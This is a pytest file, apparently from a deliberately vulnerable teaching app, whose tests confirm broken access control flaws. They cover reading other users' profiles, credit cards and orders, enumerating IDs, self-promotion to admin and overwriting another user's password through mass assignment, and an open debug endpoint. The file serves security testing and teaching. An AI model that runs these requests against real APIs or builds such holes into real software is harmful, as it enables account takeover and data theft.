"""
A01:2021 Broken Access Control — IDOR, missing authentication, mass assignment.

Each test asserts that the access-control flaw is present and exploitable.
"""
import pytest

from conftest import USER1, USER2, bearer

pytestmark = pytest.mark.vulnerable


class TestIDOR:
    def test_user_profile_readable_without_any_token(self, api):
        r = api.get(f"/api/users/{USER2['id']}")
        assert r.status_code == 200
        assert r.json()["username"] == USER2["username"]

    def test_user_can_read_another_users_profile(self, api, user_token):
        r = api.get(f"/api/users/{USER2['id']}", headers=bearer(user_token))
        assert r.status_code == 200
        assert r.json()["credit_card"] == USER2["credit_card"]

    def test_order_of_another_user_is_readable(self, api, user_token):
        # Order 2 belongs to user2 (id 3); we are user1.
        r = api.get("/api/orders/2", headers=bearer(user_token))
        assert r.status_code == 200
        assert r.json()["user_id"] == USER2["id"]

    def test_sequential_ids_allow_enumerating_all_users(self, api):
        found = [api.get(f"/api/users/{i}") for i in range(1, 4)]
        assert [r.status_code for r in found] == [200, 200, 200]


class TestMassAssignment:
    """PUT /api/users/:id copies every body field into the UPDATE statement."""

    def test_user_can_promote_themselves_to_admin(self, api):
        user_id, username, password = api.register()
        assert api.login(username, password)["user"]["role"] == "user"

        r = api.put(f"/api/users/{user_id}", json={"role": "admin"})
        assert r.status_code == 200 and r.json()["updated"] == 1

        assert api.login(username, password)["user"]["role"] == "admin"

    def test_anyone_can_overwrite_another_users_password(self, api):
        victim_id, victim, _ = api.register()
        api.put(f"/api/users/{victim_id}", json={"password": "attacker-chosen"})
        assert api.login(victim, "attacker-chosen")["user"]["username"] == victim

    def test_unknown_column_name_reaches_the_sql_statement(self, api):
        r = api.put(f"/api/users/{USER1['id']}", json={"no_such_column": "x"})
        assert r.status_code == 400
        assert "no such column" in r.json()["error"]


class TestMissingFunctionLevelAuth:
    def test_debug_endpoint_open_to_anonymous_users(self, api):
        r = api.get("/api/debug")
        assert r.status_code == 200
        assert {"env", "cwd", "nodeVersion"} <= r.json().keys()
